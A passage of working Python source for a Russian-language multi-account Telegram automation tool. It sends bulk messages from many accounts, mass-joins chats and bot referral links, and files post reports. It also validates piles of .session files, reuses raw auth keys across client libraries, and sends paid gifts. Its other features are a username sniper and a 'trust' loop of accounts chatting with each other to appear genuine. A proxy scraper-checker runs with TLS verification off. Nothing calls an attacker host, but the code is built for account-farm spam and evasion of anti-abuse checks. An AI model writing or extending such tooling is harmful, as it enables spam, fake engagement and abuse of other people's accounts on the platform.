        print(" [2] Жалоба на пост")
        print(" [0] Назад")
        print("")
        choice = ask("Выбор").strip()
        if choice in ("0", ""):
            return
        if choice == "1":
            await br_run_menu(accounts)
        elif choice == "2":
            await run_report(accounts)
        else:
            print("Неверный выбор.")
        try:
            input("Enter для продолжения...")
        except EOFError:
            return


# ─── сообщения и ссылки ──────────────────────────────────────


async def run_send(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return
    target = ask("Кому (@username, ID, номер)")
    text = ask("Текст")
    if not (target and text):
        print("Заполните поля.")
        return
    for idx, app in enumerate(targets, 1):
        try:
            await app.send_message(chat_id=target, text=text)
            print(f"[{idx}] отправлено с +{_phone(app)}")
        except Exception as exc:
            print(f"[{idx}] ошибка {_name(app)}: {exc}")


def _parse_bot_link(link: str):
    if "://" not in link:
        link = "https://" + link
    parsed = urlparse(link)
    parts = [part for part in parsed.path.split("/") if part]
    if not parts:
        return None, None
    params = parse_qs(parsed.query)
    for key in ("start", "startgroup"):
        values = params.get(key)
        if values and values[0]:
            return parts[0], values[0]
    return None, None


async def _start_bot(app, bot_username: str, start_param: str) -> None:
    peer = await app.resolve_peer(bot_username)
    bot_input = InputUser(user_id=peer.user_id, access_hash=peer.access_hash)
    await app.invoke(
        StartBot(
            bot=bot_input,
            peer=peer,
            random_id=random.getrandbits(63),
            start_param=start_param,
        )
    )


async def run_join(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return
    link = ask("Ссылка (реф, бот, чат)")
    if not link:
        return

    for idx, app in enumerate(targets, 1):
        try:
            bot, param = _parse_bot_link(link)
            if bot and param:
                await _start_bot(app, bot, param)
                print(f"[{idx}] бот {bot} запущен на +{_phone(app)}")
            elif "/+" in link or "joinchat/" in link:
                await app.join_chat(link)
                print(f"[{idx}] приватный чат на +{_phone(app)}")
            else:
                target = link.replace("https://t.me/", "").replace("t.me/", "")
                target = target.split("?")[0].strip("/")
                await app.join_chat(target)
                print(f"[{idx}] чат {target} на +{_phone(app)}")
        except Exception as exc:
            print(f"[{idx}] ошибка {_name(app)}: {exc}")


# ─── профиль ─────────────────────────────────────────────────


async def _update_profile(
    app,
    first_name=None,
    last_name=None,
    username=None,
    avatar=None,
):
    try:
        if first_name is not None or last_name is not None:
            await app.update_profile(first_name=first_name, last_name=last_name)
            print("  имя/фамилия обновлены")
        if username is not None:
            await app.set_username(username)
            print(f"  @{username}")
        if avatar and os.path.exists(avatar):
            await app.set_profile_photo(photo=avatar)
            print("  аватар обновлён")
    except Exception as exc:
        print(f"  ошибка: {exc}")


async def run_profile(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return
    first = ask("Новое имя (Enter=пропустить)") or None
    last = ask("Новая фамилия (Enter=пропустить)") or None
    username = None
    if len(targets) == 1:
        username = ask("Новый юзернейм (Enter=пропустить)") or None
    avatar = ask("Путь к фото (Enter=пропустить)") or None

    for idx, app in enumerate(targets, 1):
        print(f"[{idx}] обновление (+{_phone(app)})")
        await _update_profile(app, first, last, username, avatar)


# ─── завершение чужих сессий ─────────────────────────────────


async def run_terminate(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return
    for idx, app in enumerate(targets, 1):
        try:
            auth = await app.invoke(GetAuthorizations())
            killed = 0
            for item in auth.authorizations:
                if item.current:
                    continue
                try:
                    await app.invoke(ResetAuthorization(hash=item.hash))
                    killed += 1
                except Exception:
                    pass
            print(f"[{idx}] +{_phone(app)}: убито {killed}")
        except Exception as exc:
            print(f"[{idx}] ошибка {_name(app)}: {exc}")


# ─── подарки Telegram Stars ──────────────────────────────────


DC_IP_MAP = {
    1: ("149.154.175.53", 443),
    2: ("149.154.167.51", 443),
    3: ("149.154.175.100", 443),
    4: ("149.154.167.91", 443),
    5: ("91.108.56.130", 443),
}

GIFT_CATALOG = [
    ("❤️", 15, 5170145012310081615),
    ("🧸", 15, 5170233102089322756),
    ("🎁", 25, 5170250947678437525),
    ("🌹", 25, 5168103777563050263),
    ("🎂", 50, 5170144170496491616),
    ("💐", 50, 5170314324215857265),
    ("🚀", 50, 5170564780938756245),
    ("🍾", 50, 6028601630662853006),
    ("кубок", 100, 5168043875654172773),
    ("💍", 100, 5170690322832818290),
    ("алмаз", 100, 5170521118301225164),
]


def _telethon_session_from_pyrogram(session_file_path):
    from telethon.sessions import MemorySession
    from telethon.crypto import AuthKey

    conn = sqlite3.connect(session_file_path)
    try:
        cur = conn.cursor()
        cur.execute("SELECT dc_id, auth_key FROM sessions LIMIT 1")
        row = cur.fetchone()
    finally:
        conn.close()

    if not row:
        raise ValueError("Не удалось прочитать авторизационные данные.")
    dc_id, auth_key_bytes = row
    ip, port = DC_IP_MAP.get(dc_id, ("149.154.167.51", 443))
    session = MemorySession()
    session.set_dc(dc_id, ip, port)
    session.auth_key = AuthKey(auth_key_bytes)
    return session


async def run_gift(accounts) -> None:
    targets = select_accounts(accounts)
    if not targets:
        return

    try:
        from telethon import TelegramClient, types
        from telethon.tl import functions as tl_functions
    except ImportError:
        print("Нужен telethon: pip install telethon")
        return
    if not hasattr(types, "InputInvoiceStarGift") or not hasattr(
        tl_functions.payments, "SendStarsFormRequest"
    ):
        print(
            "Версия Telethon не поддерживает Telegram Stars. "
            "Обнови: pip install -U telethon"
        )
        return

    print("=== КАТАЛОГ ПОДАРКОВ ===")
    for emoji, stars, gift_id in GIFT_CATALOG:
        print(f"  {emoji} {stars} {gift_id}")

    gid_raw = ask("ID подарка")
    if not gid_raw.isdigit():
        print("ID должен быть числом.")
        return
    gift_id = int(gid_raw)
    message_text = ask("Подпись (Enter=без)") or None
    recipient = ask("ID/@username получателя")
    if not recipient:
        return

    for app in targets:
        try:
            session = _telethon_session_from_pyrogram(app.session_file_path)
        except Exception as exc:
            print(f"Ошибка чтения {_name(app)}: {exc}")
            continue
        client = TelegramClient(session, API_ID, API_HASH)
        try:
            await client.connect()
            if not await client.is_user_authorized():
                print(f"{_name(app)} не авторизована")
                continue
            entity = await client.get_entity(
                int(recipient) if recipient.lstrip("-").isdigit() else recipient
            )
            peer = await client.get_input_entity(entity)
            text = (
                types.TextWithEntities(text=message_text, entities=[])
                if message_text
                else None
            )
            invoice = types.InputInvoiceStarGift(
                peer=peer, gift_id=gift_id, message=text
            )
            form = await client(
                tl_functions.payments.GetPaymentFormRequest(invoice=invoice)
            )
            await client(
                tl_functions.payments.SendStarsFormRequest(
                    form_id=form.form_id, invoice=invoice
                )
            )
            print(f"Подарок отправлен с +{_phone(app)}")
        except Exception as exc:
            print(f"Ошибка {_name(app)}: {exc}")
        finally:
            try:
                await client.disconnect()
            except Exception:
                pass


# ─── проверка сессий ─────────────────────────────────────────


def detect_session_type(path: str) -> str:
    if not os.path.exists(path):
        return "NOT_FOUND"
    try:
        conn = sqlite3.connect(path)
        try:
            cur = conn.cursor()
            cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
            tables = {row[0] for row in cur.fetchall()}
            if "sessions" not in tables:
                return "NO_SESSIONS"
            cur.execute("PRAGMA table_info(sessions)")
            cols = {row[1] for row in cur.fetchall()}
        finally:
            conn.close()
        if {"auth_key", "server_address", "port", "dc_id"} <= cols:
            return "TELETHON"
        if {"auth_key", "dc_id", "api_id"} <= cols:
            return "PYROGRAM"
        return "UNKNOWN"
    except sqlite3.DatabaseError:
        return "NOT_SQLITE"


async def _check_telethon_session(path: str):
    from telethon import TelegramClient
    from telethon.errors import (
        AuthKeyDuplicatedError,
        AuthKeyUnregisteredError,
        FloodWaitError,
        SessionPasswordNeededError,
        UserDeactivatedBanError,
        UserDeactivatedError,
    )

    stem = os.path.splitext(os.path.basename(path))[0]
    client = TelegramClient(
        path[:-len(".session")],
        API_ID,
        API_HASH,
        connection_retries=1,
        retry_delay=0,
        timeout=CONNECT_TIMEOUT,
        request_retries=1,
        auto_reconnect=False,
    )
    result = {"session": stem, "status": "ERROR", "detail": ""}
    try:
        await asyncio.wait_for(client.connect(), timeout=CHECK_TIMEOUT)
        if not await client.is_user_authorized():
            result.update(status="INVALID", detail="unauthorized")
            return result
        me = await asyncio.wait_for(client.get_me(), timeout=CHECK_TIMEOUT)
        result.update(
            status="VALID",
            detail=(
                f"id={me.id} @{me.username or '-'} "
                f"+{me.phone or '-'} {me.first_name or ''}"
            ).strip(),
        )
    except asyncio.TimeoutError:
        result.update(status="TIMEOUT", detail=f"timeout {CHECK_TIMEOUT}s")
    except SessionPasswordNeededError:
        result.update(status="VALID_2FA", detail="password needed")
    except (
        AuthKeyUnregisteredError,
        AuthKeyDuplicatedError,
        UserDeactivatedError,
        UserDeactivatedBanError,
    ) as exc:
        result.update(status="INVALID", detail=type(exc).__name__)
    except FloodWaitError as exc:
        result.update(status="FLOOD", detail=f"wait {exc.seconds}s")
    except Exception as exc:
        result.update(status="INVALID", detail=f"{type(exc).__name__}: {exc}")
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def _check_session_file(path: str):
    stem = os.path.splitext(os.path.basename(path))[0]
    fmt = detect_session_type(path)
    if fmt == "TELETHON":
        try:
            return await _check_telethon_session(path)
        except ImportError:
            return {
                "session": stem,
                "status": "SKIP",
                "detail": "формат telethon (модуль telethon не установлен)",
            }
    if fmt != "PYROGRAM":
        return {
            "session": stem,
            "status": "SKIP",
            "detail": f"формат {fmt}",
        }

    client = Client(
        os.path.join(SESSIONS_DIR, stem),
        api_id=API_ID,
        api_hash=API_HASH,
        no_updates=True,
        connection_retries=1,
        retry_delay=0,
        timeout=CONNECT_TIMEOUT,
        request_retries=1,
    )
    result = {"session": stem, "status": "ERROR", "detail": ""}
    try:
        authorized = await asyncio.wait_for(
            client.connect(), timeout=CHECK_TIMEOUT
        )
        if not authorized:
            result.update(status="INVALID", detail="unauthorized")
            return result
        me = await asyncio.wait_for(client.get_me(), timeout=CHECK_TIMEOUT)
        result.update(
            status="VALID",
            detail=(
                f"id={me.id} @{me.username or '-'} "
                f"+{me.phone_number or '-'} {me.first_name or ''}"
            ).strip(),
        )
    except asyncio.TimeoutError:
        result.update(status="TIMEOUT", detail=f"timeout {CHECK_TIMEOUT}s")
    except FloodWait as exc:
        result.update(status="FLOOD", detail=f"wait {exc.value}s")
    except Exception as exc:
        result.update(
            status="INVALID", detail=f"{type(exc).__name__}: {exc}"
        )
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def _check_active_account(app):
    stem = getattr(app, "_lite_stem", getattr(app, "name", "?"))
    result = {"session": stem, "status": "ERROR", "detail": ""}
    try:
        me = await asyncio.wait_for(app.get_me(), timeout=CHECK_TIMEOUT)
        result.update(
            status="VALID",
            detail=(
                f"id={me.id} @{me.username or '-'} "
                f"+{me.phone_number or '-'} {me.first_name or ''}"
            ).strip(),
        )
    except asyncio.TimeoutError:
        result.update(status="TIMEOUT", detail=f"timeout {CHECK_TIMEOUT}s")
    except FloodWait as exc:
        result.update(status="FLOOD", detail=f"wait {exc.value}s")
    except Exception as exc:
        result.update(
            status="INVALID", detail=f"{type(exc).__name__}: {exc}"
        )
    return result


async def run_session_check(accounts=None):
    ensure_sessions_dir()
    files = sorted(
        name for name in os.listdir(SESSIONS_DIR) if name.endswith(".session")
    )
    if not files:
        print("[!] В папке sessions нет .session файлов.")
        return

    print(f"[*] Найдено сессий: {len(files)}", flush=True)
    active = {
        getattr(app, "_lite_stem", None): app
        for app in (accounts or [])
        if getattr(app, "_lite_stem", None)
    }
    semaphore = asyncio.Semaphore(5)

    async def guarded(name):
        async with semaphore:
            path = os.path.join(SESSIONS_DIR, name)
            stem = name[:-len(".session")]
            # Не открываем второй клиент на файл, который уже держит меню.
            if stem in active:
                return await _check_active_account(active[stem])
            return await _check_session_file(path)

    tasks = [
        asyncio.create_task(guarded(name))
        for name in files
    ]
    stats = {}
    for done, task in enumerate(asyncio.as_completed(tasks), 1):
        result = await task
        stats[result["status"]] = stats.get(result["status"], 0) + 1
        print(
            f"({done}/{len(files)}) [{result['status']}] "
            f"{result['session']} | {result['detail']}",
            flush=True,
        )

    print("\n" + "=" * 60)
    print("ИТОГИ:")
    print(f"  Всего проверено : {len(files)}")
    for status in (
        "VALID", "VALID_2FA", "INVALID", "TIMEOUT", "FLOOD", "SKIP", "ERROR"
    ):
        if status in stats:
            print(f"  {status:<15}: {stats[status]}")
    print("=" * 60)


# ─── подбор юзернеймов ───────────────────────────────────────


def is_valid_username_format(username: str) -> bool:
    return bool(USERNAME_REGEX.match(username))


def mask_variant_count(pattern: str) -> int:
    count = 1
    for char in pattern:
        if char == "+":
            count *= len(VOWELS)
        elif char == "-":
            count *= len(CONSONANTS)
        elif char == "#":
            count *= len(DIGITS)
        elif char == "*":
            count *= len(ANY_CHAR)
    return count


def generate_by_mask(pattern: str):
    pattern = pattern.strip().lower()
    pools = []
    for char in pattern:
        if char == "+":
            pools.append(VOWELS)
        elif char == "-":
            pools.append(CONSONANTS)
        elif char == "#":
            pools.append(DIGITS)
        elif char == "*":
            pools.append(ANY_CHAR)
        else:
            pools.append([char])
    raw = ("".join(chars) for chars in itertools.product(*pools))
    return [name for name in raw if is_valid_username_format(name)]


async def check_username_available(app, username: str):
    clean = username.strip().lstrip("@")
    if not is_valid_username_format(clean):
        return False, "неверный формат"
    try:
        if not app.is_connected:
            await app.connect()
        if await app.invoke(CheckUsername(username=clean)):
            return True, "свободен"
        return False, "занят"
    except UsernameOccupied:
        return False, "занят"
    except UsernameInvalid:
        return False, "зарезервирован"
    except FloodWait as exc:
        return False, f"флудвейт {exc.value}с"
    except RPCError as exc:
        message = str(exc)
        if "PURCHASE_AVAILABLE" in message or "FRAGMENT" in message:
            return False, "fragment/ton"
        return False, f"api: {message}"
    except Exception as exc:
        return False, f"сбой: {exc}"


def _username_candidates():
    print("1. Вручную (через запятую)")
    print("2. Из файла (usernames.txt)")
    print("3. По маске (+ гласные, - согласные, # цифры, * любые)")
    mode = ask("Режим ввода")

    if mode == "1":
        raw = ask("Юзернеймы через запятую")
        return [item.strip() for item in raw.split(",") if item.strip()]

    if mode == "2":
        path = ask("Путь к файлу", "usernames.txt")
        if not os.path.isabs(path):
            path = os.path.join(BASE_DIR, path)
        if not os.path.exists(path):
            print(f"Файл {path} не найден.")
            return []
        with open(path, encoding="utf-8") as handle:
            return [line.strip() for line in handle if line.strip()]

    if mode == "3":
        pattern = ask("Маска").strip().lower()
        if not pattern:
            return []
        total = mask_variant_count(pattern)
        if total > MAX_MASK_VARIANTS:
            print(
                f"Слишком много вариантов: {total} "
                f"(лимит lite — {MAX_MASK_VARIANTS})."
            )
            return []
        if total > 500 and ask("Больше 500. Продолжить? (y/n)", "n") != "y":
            return []
        produced = generate_by_mask(pattern)
        print(f"Сгенерировано: {len(produced)}")
        return produced

    return []


async def run_username_picker(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return
    app = targets[0]
    print(f"Проверку выполняет: {getattr(app.me, 'first_name', app.name)}")
    usernames = _username_candidates()
    if not usernames:
        print("Список пуст.")
        return
    auto_set = ask("Устанавливать первый свободный? (y/n)", "n").lower() == "y"

    free = []
    for username in usernames:
        name = username.strip().lstrip("@")
        ok, status = await check_username_available(app, name)
        print(f"@{name}: {status}")
        if ok:
            free.append(name)
            if auto_set:
                for target in targets:
                    try:
                        await target.set_username(name)
                        print(f"@{name} установлен на +{_phone(target)}")
                        break
                    except Exception as exc:
                        print(f"{_name(target)}: {exc}")
                break
        await asyncio.sleep(1.5)

    if free:
        with open(FREE_USERNAMES_FILE, "a", encoding="utf-8") as handle:
            for name in free:
                handle.write(name + "\n")
        print(f"Свободно {len(free)}, сохранено в free_usernames.txt")
    else:
        print("Свободных нет.")


# ─── траст аккаунта ──────────────────────────────────────────


class TrustState:
    stop = False


def parse_interval(value: str) -> int:
    value = value.strip().lower()
    match = re.match(r"^(\d+)\s*(сек|с|мин|м|ч|час)?$", value)
    if not match:
        return 5
    amount = int(match.group(1))
    unit = match.group(2)
    if unit in ("мин", "м"):
        return amount * 60
    if unit in ("ч", "час"):
        return amount * 3600
    return amount


async def _ensure_joined(app, chat: str) -> None:
    try:
        await app.join_chat(chat)
    except Exception as exc:
        if "USER_ALREADY_PARTICIPANT" not in str(exc):
            print(f"[{app.name}] вход: {exc}")


async def _listen_stop():
    while not TrustState.stop:
        try:
            command = await asyncio.to_thread(input, "")
        except EOFError:
            return
        if command.strip().lower() == "stop":
            TrustState.stop = True
            print("стоп")
            break


async def run_trust_loop(accounts, chat: str, replicas):
    TrustState.stop = False
    for app in accounts:
        await _ensure_joined(app, chat)
    stop_task = asyncio.create_task(_listen_stop())
    try:
        account_cycle = itertools.cycle(accounts)
        replica_cycle = itertools.cycle(replicas)
        while not TrustState.stop:
            app = next(account_cycle)
            replica = next(replica_cycle)
            try:
                print(
                    f"+{_phone(app)} -> {replica['text']} "
                    f"(пауза {replica['delay']}с)"
                )
                await app.send_message(chat, replica["text"])
            except Exception as exc:
                print(f"+{_phone(app)}: {exc}")
            for _ in range(replica["delay"]):
                if TrustState.stop:
                    break
                await asyncio.sleep(1)
    finally:
        TrustState.stop = True
        if not stop_task.done():
            stop_task.cancel()


async def run_trust(accounts):
    targets = select_accounts(accounts)
    if not targets:
        return
    chat = ask("Ссылка на чат/группу")
    if not chat:
        return
    if ask("Добавили все аккаунты? (y/n)", "n").lower() != "y":
        print("Сначала добавьте аккаунты.")
        return
    replicas = []
    while True:
        prompt = (
            "Добавить реплику? (y/n)"
            if replicas
            else "У вас нет реплик. Добавить? (y/n)"
        )
        if ask(prompt, "n").lower() != "y":
            break
        number = len(replicas) + 1
        print(f"Реплика {number}")
        seconds = parse_interval(ask("Интервал (например, 5 сек)", "5"))
        text = ask("Текст")
        if not text:
            continue
        replicas.append({"delay": seconds, "text": text})
    if not replicas:
        return
    print("Для остановки введите 'stop'.")
    await run_trust_loop(targets, chat, replicas)


# ─── прокси-менеджер ─────────────────────────────────────────


PX_DEFAULT_SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/barry-far/V2ray-Configs/main/All_Configs_Sub.txt",
    "https://raw.githubusercontent.com/mahdibland/ShadowsocksAggregator/master/Eternity.txt",
    "https://raw.githubusercontent.com/Epodonios/v2ray-configs/main/All_Configs_Sub.txt",
]
PX_PATTERN = re.compile(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}):(\d{1,5})")
PX_URI_SCHEMES = (
    "vless", "vmess", "trojan", "ss", "ssr", "hysteria",
    "hysteria2", "hy2", "tuic", "wireguard", "wg",
)
PX_UA = (
    "Mozilla/5.0 (Linux; Android 13; Pixel 6) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36"
)
PX_IP_ECHO = "https://api.ipify.org"
PX_HTTP_LIKE = {"http", "https", "socks4", "socks5"}
PX_DB_WRITE_LOCK = asyncio.Lock()
PX_SCHEMA = """
CREATE TABLE IF NOT EXISTS proxies (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    ip TEXT NOT NULL, port INTEGER NOT NULL, protocol TEXT NOT NULL DEFAULT 'http',
    alive INTEGER DEFAULT NULL, latency_ms REAL DEFAULT NULL, status_code INTEGER DEFAULT NULL,
    target TEXT DEFAULT NULL, method TEXT DEFAULT NULL, checked_at TEXT DEFAULT NULL,
    source TEXT DEFAULT NULL, exit_ip TEXT DEFAULT NULL, raw TEXT DEFAULT NULL,
    UNIQUE(ip, port, protocol));
CREATE TABLE IF NOT EXISTS sources (
    id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT NOT NULL UNIQUE,
    enabled INTEGER DEFAULT 1, added_at TEXT DEFAULT CURRENT_TIMESTAMP);
CREATE INDEX IF NOT EXISTS idx_alive ON proxies(alive);
CREATE INDEX IF NOT EXISTS idx_proto ON proxies(protocol);
"""


def _px_connect():
    return aiosqlite.connect(PX_DB_PATH, timeout=30)


async def px_init_db() -> None:
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        await db.execute("PRAGMA journal_mode=WAL")
        await db.execute("PRAGMA synchronous=NORMAL")
        await db.executescript(PX_SCHEMA)
        for column in ("exit_ip", "raw"):
            try:
                await db.execute(f"ALTER TABLE proxies ADD COLUMN {column} TEXT")
                await db.commit()
            except aiosqlite.OperationalError:
                pass
        cur = await db.execute("SELECT COUNT(*) FROM sources")
        (count,) = await cur.fetchone()
        if count == 0:
            await db.executemany(
                "INSERT OR IGNORE INTO sources (url) VALUES (?)",
                [(url,) for url in PX_DEFAULT_SOURCES],
            )
            await db.commit()


def px_detect_proto(url: str) -> str:
    low = url.lower()
    if "socks5" in low:
        return "socks5"
    if "socks4" in low:
        return "socks4"
    if "socks" in low:
        return "socks5"
    if any(item in low for item in ("v2ray", "vless", "vmess")):
        return "mixed"
    if "shadow" in low or "ss-" in low:
        return "mixed"
    return "http"


def _px_parse_vmess(value: str):
    try:
        body = value[len("vmess://"):].strip()
        padding = "=" * (-len(body) % 4)
        data = json.loads(
            base64.b64decode(body + padding).decode("utf-8", "ignore")
        )
        host = data.get("add") or data.get("host")
        port = int(data.get("port") or 0)
        if host and port:
            return host, port, "vmess"
    except Exception:
        pass
    return None


def _px_parse_uri(value: str):
    try:
        parsed = urlsplit(value)
    except Exception:
        return None
    scheme = parsed.scheme.lower()
    if scheme not in PX_URI_SCHEMES:
        return None
    host = parsed.hostname
    port = parsed.port
    if not host or not port:
        if parsed.netloc:
            match = re.match(r"^([^:@]+)@?([^:@]*)?:?(\d+)?", parsed.netloc)
            if match:
                host = host or match.group(2) or match.group(1)
                port = port or (
                    int(match.group(3)) if match.group(3) else None
                )
    if not host or not port:
        return None
    proto = "hy2" if scheme in ("hysteria2", "hy2") else scheme
    return host, int(port), proto


def px_parse(text: str, source: str = ""):
    ip_rows = set()
    uri_rows = {}
    for match in PX_PATTERN.finditer(text):
        ip, port = match.group(1), int(match.group(2))
        if all(0 <= int(octet) <= 255 for octet in ip.split(".")) and 1 <= port <= 65535:
            ip_rows.add((ip, port, px_detect_proto(source)))
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        low = line.lower()
        if low.startswith("vmess://"):
            row = _px_parse_vmess(line)
            if row:
                uri_rows.setdefault(row, line)
        elif low.startswith(PX_URI_SCHEMES):
            row = _px_parse_uri(line)
            if row:
                uri_rows.setdefault(row, line)
    for (host, port, proto), raw in uri_rows.items():
        if re.fullmatch(r"\d{1,3}(\.\d{1,3}){3}", host):
            ip_rows.add((host, port, proto))
    return ip_rows, uri_rows


async def px_add_proxies(rows, source=None) -> int:
    if not rows:
        return 0
    async with PX_DB_WRITE_LOCK:
        async with _px_connect() as db:
            await db.execute("PRAGMA busy_timeout=30000")
            before = db.total_changes
            await db.executemany(
                "INSERT OR IGNORE INTO proxies (ip, port, protocol, source) "
                "VALUES (?,?,?,?)",
                [(ip, port, proto, source) for ip, port, proto in rows],
            )
            await db.commit()
            return db.total_changes - before


async def px_add_uri_rows(uri_rows, source=None) -> int:
    if not uri_rows:
        return 0
    async with PX_DB_WRITE_LOCK:
        async with _px_connect() as db:
            await db.execute("PRAGMA busy_timeout=30000")
            before = db.total_changes
            await db.executemany(
                "INSERT OR IGNORE INTO proxies "
                "(ip, port, protocol, source, raw) VALUES (?,?,?,?,?)",
                [
                    (host, port, proto, source, raw)
                    for (host, port, proto), raw in uri_rows.items()
                ],
            )
            await db.commit()
            return db.total_changes - before


async def px_get_unchecked(limit=2000, alive_filter=None, protocols=None):
    query = "SELECT id, ip, port, protocol, raw FROM proxies WHERE 1=1"
    params = []
    if alive_filter is None:
        query += " AND (checked_at IS NULL OR checked_at < datetime('now','-6 hours'))"
    elif alive_filter:
        query += " AND alive=1"
    else:
        query += " AND alive=0"
    if protocols:
        placeholders = ",".join("?" * len(protocols))
        query += f" AND protocol IN ({placeholders})"
        params.extend(protocols)
    query += " LIMIT ?"
    params.append(limit)
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        cur = await db.execute(query, params)
        return await cur.fetchall()


async def px_update_check(pid, alive, latency, status, target, method, exit_ip=None):
    async with PX_DB_WRITE_LOCK:
        async with _px_connect() as db:
            await db.execute("PRAGMA busy_timeout=30000")
            await db.execute(
                "UPDATE proxies SET alive=?, latency_ms=?, status_code=?, "
                "target=?, method=?, exit_ip=?, checked_at=datetime('now') "
                "WHERE id=?",
                (
                    1 if alive else 0,
                    latency,
                    status,
                    target,
                    method,
                    exit_ip,
                    pid,
                ),
            )
            await db.commit()


async def px_list_proxies(alive=None, protocol=None, limit=500):
    query = (
        "SELECT ip, port, protocol, alive, latency_ms, status_code, exit_ip, "
        "target, method, checked_at, source, raw FROM proxies WHERE 1=1"
    )
    params = []
    if alive is not None:
        query += " AND alive=?"
        params.append(1 if alive else 0)
    if protocol:
        query += " AND protocol=?"
        params.append(protocol)
    query += " ORDER BY COALESCE(latency_ms, 99999) ASC LIMIT ?"
    params.append(limit)
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        cur = await db.execute(query, params)
        columns = [column[0] for column in cur.description]
        return [dict(zip(columns, row)) for row in await cur.fetchall()]


async def px_list_protocols():
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        cur = await db.execute(
            "SELECT protocol, COUNT(*) FROM proxies "
            "GROUP BY protocol ORDER BY 2 DESC"
        )
        return await cur.fetchall()


async def px_stats():
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        cur = await db.execute(
            "SELECT COUNT(*), COALESCE(SUM(alive=1),0), "
            "COALESCE(SUM(checked_at IS NOT NULL),0) FROM proxies"
        )
        total, alive, checked = await cur.fetchone()
        return {"total": total, "alive": alive, "checked": checked}


async def px_list_sources():
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        cur = await db.execute(
            "SELECT id, url, enabled FROM sources ORDER BY id"
        )
        return await cur.fetchall()


async def px_add_source(url: str) -> bool:
    async with PX_DB_WRITE_LOCK:
        async with _px_connect() as db:
            await db.execute("PRAGMA busy_timeout=30000")
            try:
                await db.execute(
                    "INSERT INTO sources (url) VALUES (?)", (url,)
                )
                await db.commit()
                return True
            except aiosqlite.IntegrityError:
                return False


async def px_delete_source(source_id: int) -> int:
    async with PX_DB_WRITE_LOCK:
        async with _px_connect() as db:
            await db.execute("PRAGMA busy_timeout=30000")
            cur = await db.execute(
                "DELETE FROM sources WHERE id=?", (source_id,)
            )
            await db.commit()
            return cur.rowcount


async def px_toggle_source(source_id: int) -> int:
    async with PX_DB_WRITE_LOCK:
        async with _px_connect() as db:
            await db.execute("PRAGMA busy_timeout=30000")
            cur = await db.execute(
                "UPDATE sources SET enabled=1-enabled WHERE id=?",
                (source_id,),
            )
            await db.commit()
            return cur.rowcount


async def px_cmd_scrape() -> None:
    async with _px_connect() as db:
        await db.execute("PRAGMA busy_timeout=30000")
        cur = await db.execute(
            "SELECT url FROM sources WHERE enabled=1"
        )
        urls = [row[0] for row in await cur.fetchall()]
    if not urls:
        print("Нет включённых источников.")
        return
    total_new = 0
    total_uri = 0
    async with httpx.AsyncClient(
        headers={"User-Agent": PX_UA}, timeout=30, follow_redirects=True
    ) as client:
        for url in urls:
            try:
                response = await client.get(url)
                if response.status_code != 200:
                    print(f"[skip] {url} -> {response.status_code}")
                    continue
                ip_rows, uri_rows = px_parse(response.text, source=url)
                added = await px_add_proxies(ip_rows, source=url)
                added_uri = await px_add_uri_rows(uri_rows, source=url)
                total_new += added
                total_uri += added_uri
                print(f"[ok]   {url}")
                print(
                    f"       ip: {len(ip_rows)} новых {added} | "
                    f"uri: {len(uri_rows)} новых {added_uri}"
                )
            except Exception as exc:
                print(f"[err]  {url} -> {type(exc).__name__}: {exc}")
    print(f"\nВсего новых IP-прокси: {total_new}")
    print(f"Всего новых URI-конфигов: {total_uri}")


async def px_get_exit_ip(client):
    try:
        response = await client.get(PX_IP_ECHO, timeout=5)
        if response.status_code == 200:
            return response.text.strip()
    except Exception:
        pass
    return None


async def px_check_one(sem, proxy, target, method, timeout=10.0, progress=None):
    pid, ip, port, proto, raw = proxy
    async with sem:
        if proto not in PX_HTTP_LIKE:
            await px_update_check(pid, False, None, None, target, method, None)
            if progress is not None:
                progress(False, proxy, None, None, None, "unsupported")
            return False
        scheme = (
            "socks5" if proto == "socks5"
            else ("socks4" if proto == "socks4" else "http")
        )
        proxy_url = f"{scheme}://{ip}:{port}"
        started = time.perf_counter()
        try:
            async with httpx.AsyncClient(
                proxy=proxy_url,
                timeout=timeout,
                verify=False,
                headers={"User-Agent": PX_UA},
                follow_redirects=True,
            ) as client:
                response = await client.request(method, target)
                latency = (time.perf_counter() - started) * 1000
                alive = response.status_code < 400
                if method == "HEAD" and response.status_code in (403, 405):
                    response = await client.get(target)
                    latency = (time.perf_counter() - started) * 1000
                    alive = response.status_code < 400
                exit_ip = await px_get_exit_ip(client) if alive else None
            await px_update_check(
                pid, alive, round(latency, 1), response.status_code,
                target, method, exit_ip,
            )
            if progress is not None:
                progress(
                    alive, proxy, latency, response.status_code, exit_ip, None
                )
            return alive
        except Exception as exc:
            await px_update_check(pid, False, None, None, target, method, None)
            if progress is not None:
                progress(False, proxy, None, None, None, type(exc).__name__)
            return False


async def px_cmd_check(target, method, limit, concurrency, only_alive=False,
                       protocols=None) -> None:
    method = method.upper()
    rows = await px_get_unchecked(
        limit=limit,
        alive_filter=(True if only_alive else None),
        protocols=protocols,
    )
